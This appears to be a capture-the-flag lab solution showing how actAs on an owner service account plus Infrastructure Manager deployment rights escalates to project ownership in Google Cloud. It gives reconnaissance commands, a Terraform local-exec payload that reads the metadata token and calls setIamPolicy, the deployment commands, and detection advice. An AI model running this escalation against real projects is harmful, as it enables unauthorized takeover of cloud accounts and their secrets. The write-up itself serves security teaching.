# Solution: Infrastructure Manager Deployment Create with actAs to Admin (Cloud Build IMDS)

Infrastructure as Code services are a recurring blind spot in cloud privilege-escalation work. They exist precisely to run arbitrary, author-supplied configuration with elevated credentials, which makes them ideal escalation primitives when a low-privilege identity can both submit the configuration and choose the identity it runs as. Google Cloud's Infrastructure Manager is one of these: it executes your Terraform blueprint inside a Google-managed Cloud Build container, authenticated as whatever service account you pin the deployment to.

This lab shows why `iam.serviceAccounts.actAs` on a privileged service account, combined with the ability to create an Infrastructure Manager deployment, is a full path to project ownership. You do not need to steal a credential or reach an attacker-controlled endpoint. You simply ask Infrastructure Manager to run your code as a service account that holds `roles/owner`, and your code grants you ownership from inside the container.

The technique is self-contained and quiet. The privileged token never leaves the Cloud Build container, so there is no exfiltration to detect on the wire. The only observable artifact is the IAM policy change itself, which is exactly what a defender must learn to watch for.

## The Challenge

You start with the credentials of `pl-prod-im001-start`, a service account that holds no project-level roles of its own. Through two tightly scoped custom roles, it has been granted:

- `iam.serviceAccounts.actAs`, bound directly on the `pl-prod-im001-target` service account (and nowhere else).
- `config.deployments.create` at the project level.

`pl-prod-im001-target` holds `roles/owner` on the project. Your goal is to reach that privilege and use it to read a CTF flag stored in Secret Manager as `pl-gcp-inframanager-001-flag`. Your own service account cannot read that secret today, because it has no project role at all.

The lab also provisions several things that are *not* your permissions but that the attack depends on: the Infrastructure Manager service agent holds actAs on the target SA (so it can launch the Cloud Build worker as the target), the target SA holds the `config.deployments.getState/updateState/getLock` permissions its state-backend sidecar needs, and the target SA holds `roles/storage.admin` on the deployment artifacts bucket. These model a realistic Infrastructure Manager setup rather than extra attacker capability.

## Reconnaissance

First, confirm who you are and prove you are starting from zero. Impersonate the starting service account and check that it cannot read the flag:

```bash
gcloud auth print-access-token \
    --impersonate-service-account=pl-prod-im001-start@PROJECT_ID.iam.gserviceaccount.com

gcloud secrets versions access latest \
    --secret=pl-gcp-inframanager-001-flag \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-im001-start@PROJECT_ID.iam.gserviceaccount.com
# Expected: PERMISSION_DENIED
```

Now look for the escalation primitive. Enumerate the project's service accounts and inspect the IAM policy on each one to find a service account on which you hold `iam.serviceAccounts.actAs`:

```bash
gcloud iam service-accounts list --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-im001-start@PROJECT_ID.iam.gserviceaccount.com

gcloud iam service-accounts get-iam-policy \
    pl-prod-im001-target@PROJECT_ID.iam.gserviceaccount.com \
    --impersonate-service-account=pl-prod-im001-start@PROJECT_ID.iam.gserviceaccount.com
```

The actAs grant lives in the target service account's *own* IAM policy, not the project policy, so it will never show up in `gcloud projects get-iam-policy`. Confirm the target is worth the effort by checking that it holds `roles/owner`:

```bash
gcloud projects get-iam-policy PROJECT_ID --format=json \
    | jq '.bindings[] | select(.role == "roles/owner")'
```

You now know the shape of the attack: you can create Infrastructure Manager deployments, and you can make them run as a service account that owns the project.

## Exploitation

The key insight is that an Infrastructure Manager deployment runs your Terraform blueprint inside a Google-managed Cloud Build container, authenticated as the deployment's service account. A `null_resource` with a `local-exec` provisioner lets you run arbitrary shell inside that container. From there, the target SA's OAuth token is available at the standard GCE metadata endpoint, and you can call any Google API directly as the target.

Build the malicious blueprint. It reads the container's token, fetches the current project IAM policy, appends your starting service account to `roles/owner` (preserving the existing bindings so you do not clobber anyone), and writes it back with `setIamPolicy`:

```hcl
resource "null_resource" "pl_im001_pwn" {
  provisioner "local-exec" {
    interpreter = ["/bin/bash", "-c"]
    command     = <<-EOT
      set -e
      TOKEN=$(curl -s -H "Metadata-Flavor: Google" \
        "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" \
        | jq -r '.access_token')
      CURRENT_POLICY=$(curl -s -X POST -H "Authorization: Bearer $TOKEN" \
        -H "Content-Type: application/json" \
        "https://cloudresourcemanager.googleapis.com/v1/projects/PROJECT_ID:getIamPolicy")
      NEW_BODY=$(printf '%s' "$CURRENT_POLICY" \
        | jq --arg m "serviceAccount:pl-prod-im001-start@PROJECT_ID.iam.gserviceaccount.com" \
        '... add $m to roles/owner, preserving existing bindings ... | {policy: .}')
      curl -s -X POST -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
        -d "$NEW_BODY" \
        "https://cloudresourcemanager.googleapis.com/v1/projects/PROJECT_ID:setIamPolicy"
    EOT
  }
}
```

Two details matter. First, use `jq` — the Infrastructure Manager runner image has it, but `python3` and `gcloud` are not available inside that container. Second, do **not** declare a `terraform { backend ... }` block: Infrastructure Manager manages its own state and rejects any blueprint that declares a backend.

Stage the blueprint in the source bucket (this is lab staging, done as your deployer identity):

```bash
gsutil cp main.tf gs://pl-im001-src-PROJECT_ID-SUFFIX/tf-poc/main.tf
```

Now create the deployment as the starting service account, pinned to run as the target. This is where `actAs` is enforced — first at deployment creation, then again by the IM service agent when it launches Cloud Build:

```bash
gcloud infra-manager deployments apply pl-im001-pwn-SUFFIX \
    --project=PROJECT_ID \
    --location=REGION \
    --service-account=projects/PROJECT_ID/serviceAccounts/pl-prod-im001-target@PROJECT_ID.iam.gserviceaccount.com \
    --gcs-source=gs://pl-im001-src-PROJECT_ID-SUFFIX/tf-poc \
    --artifacts-gcs-bucket=gs://pl-im001-art-PROJECT_ID-SUFFIX/artifacts \
    --impersonate-service-account=pl-prod-im001-start@PROJECT_ID.iam.gserviceaccount.com \
    --async --quiet
```

Do not pass `--worker-pool`: supplying one causes `REVISION_FAILED` for this path. For the raw-API minimum, the same operation is a single `POST` to the Config v1 `deployments.create` endpoint with a `serviceAccount` and `terraformBlueprint.gcsSource` body, which avoids the `resourcemanager.projects.get` call that `gcloud` makes:

```bash
curl -X POST \
  -H "Authorization: Bearer $(gcloud auth print-access-token --impersonate-service-account=pl-prod-im001-start@PROJECT_ID.iam.gserviceaccount.com)" \
  -H "Content-Type: application/json" \
  -d '{"serviceAccount":"projects/PROJECT_ID/serviceAccounts/pl-prod-im001-target@PROJECT_ID.iam.gserviceaccount.com","artifactsGcsBucket":"gs://pl-im001-art-PROJECT_ID-SUFFIX/artifacts","terraformBlueprint":{"gcsSource":"gs://pl-im001-src-PROJECT_ID-SUFFIX/tf-poc"}}' \
  "https://config.googleapis.com/v1/projects/PROJECT_ID/locations/REGION/deployments?deploymentId=pl-im001-pwn-SUFFIX"
```

## Verification

Infrastructure Manager plus Cloud Build is slow — allow up to six minutes. Poll the deployment until it reaches `ACTIVE`, which means the Cloud Build `terraform apply` finished and the `local-exec` provisioner has already fired:

```bash
gcloud infra-manager deployments describe pl-im001-pwn-SUFFIX \
    --project=PROJECT_ID --location=REGION \
    --impersonate-service-account=pl-prod-im001-start@PROJECT_ID.iam.gserviceaccount.com \
    --format='value(state)'
```

Then confirm the IAM mutation landed by checking that your starting service account now appears in `roles/owner`:

```bash
gcloud projects get-iam-policy PROJECT_ID --format=json \
    | jq '.bindings[] | select(.role == "roles/owner") | .members'
# Should include: "serviceAccount:pl-prod-im001-start@PROJECT_ID.iam.gserviceaccount.com"
```

## Capture the Flag

You are now `roles/owner`. Read the CTF flag using the starting service account's own newly elevated credentials — no stolen token required:

```bash
gcloud secrets versions access latest \
    --secret=pl-gcp-inframanager-001-flag \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-im001-start@PROJECT_ID.iam.gserviceaccount.com
```

The read succeeds because `roles/owner` natively includes `secretmanager.versions.access`. The on-container provisioner granted your starting service account that role, so the very identity you began with — which was denied this secret during reconnaissance — can now read it directly. IAM can take a minute to propagate; retry if the read is briefly denied.

## What Happened

You turned a scoped `iam.serviceAccounts.actAs` grant plus `config.deployments.create` into full project ownership. Infrastructure Manager ran your Terraform blueprint inside a Cloud Build container authenticated as a `roles/owner` service account, and a `local-exec` provisioner used that identity to add you to `roles/owner` via `setIamPolicy`. The privileged token never left the container, so there was nothing to exfiltrate and no attacker callback to detect.

In real environments this is the Infrastructure-as-Code analog of the AWS `iam:PassRole` + create-with-role family: any service that runs caller-supplied code as a caller-chosen identity becomes a privilege-escalation engine the moment a low-privilege principal can both submit the code and pick a privileged identity for it. The defensive lessons are to keep the identities IaC deployments run as least-privileged, to treat `actAs` on a privileged service account as a toxic pairing with any deployment-create permission, and to alert on `SetIamPolicy` calls that add new `roles/owner` members — the one on-wire signal this attack produces.
